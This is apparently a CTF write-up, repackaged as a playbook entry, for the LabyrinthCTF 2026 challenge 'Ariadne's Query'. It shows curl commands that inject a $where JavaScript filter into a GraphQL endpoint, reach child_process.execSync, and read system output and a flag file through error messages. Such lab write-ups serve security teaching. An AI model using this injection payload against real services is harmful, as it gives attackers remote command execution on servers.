# 31. Ariadne's Query

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-55D549720830DCC3`
> Repository: Cryptonite-MIT/LabyrinthCTF-2026
> Original path: 31_Ariadne's_Query/README.md
> Source: https://github.com/Cryptonite-MIT/LabyrinthCTF-2026/blob/0eb9e29e23806224cfb92a1fe439726b29a17ce6/31_Ariadne's_Query/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** LabyrinthCTF 2026
**Difficulty:** 

## Description

With the whereabouts of Daedalus secured, you have just started to make your way towards the exit when you find a reference to another server owned by Minos. To ensure that no trace of the Minotaur is left, You decide to break in.

## Concept

With the whereabouts of Daedalus secured, you have just started to make your way towards the exit when you find a reference to another server owned by Minos. To ensure that no trace of the Minotaur is left, You decide to break in.

## Objective

Reproduce the documented solution for 31. Ariadne's Query and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solve

## Tools

curl

## Phases

### exploitation: Solve

For This Challenge you were given a Taskcluster Web Instance which is basically a tool used by Mozzila for Integration On further poking around the endpoints I found there was /graphql endpoint present. GraphQL is basically a query language for APIs where instead of hitting different URLs for different data, you send one endpoint /graphql a query describing exactly what you want, and the server returns just that. This is usually ok, as long as there are safe guards present. So now curious enough

```bash
curl -s https://ariadne-query.labyrinthctf.live/graphql \
  -H 'Content-Type: application/json' \
  --data '{"query":"query($f:JSON){expandScopes(scopes:[\"assume:anonymous\"],filter:$f)}","variables":{"f":{"$where":"(function(){throw new Error(process.getBuiltinModule(\"child_process\").execSync(\"id\").toString())})()"}}}'
```

**Expected:** {"errors":[{"message":"uid=1000(node) gid=1000(node) groups=1000(node),1000(node)\n","locations":[{"line":1,"column":16}],"path":["expandScopes"]}],"data":null}
...
❯ curl -s https://ariadne-query.labyrinthctf.live/graphql \
  -H 'Content-Type: application/json' \
  --data '{"query":"query($f:JSON){expandScopes(scopes:[\"assume:anonymous\"],filter:$f)}","variables":{"f":{"$where":"(function(){throw new Error(process.getBuiltinModule(\"child_process\").execSync(\"cat /flag/flag.txt\").toString())})()"}}}'
{"errors":[{"message":"<REDACTED_FLAG>\n","locations":[{"line":1,"column":16}],"path":["expandScopes"]}],"data":null}

## Source

- Repository: `Cryptonite-MIT/LabyrinthCTF-2026`
- Path: `31_Ariadne's_Query/README.md`
- Commit: `0eb9e29e23806224cfb92a1fe439726b29a17ce6`
- URL: https://github.com/Cryptonite-MIT/LabyrinthCTF-2026/blob/0eb9e29e23806224cfb92a1fe439726b29a17ce6/31_Ariadne's_Query/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
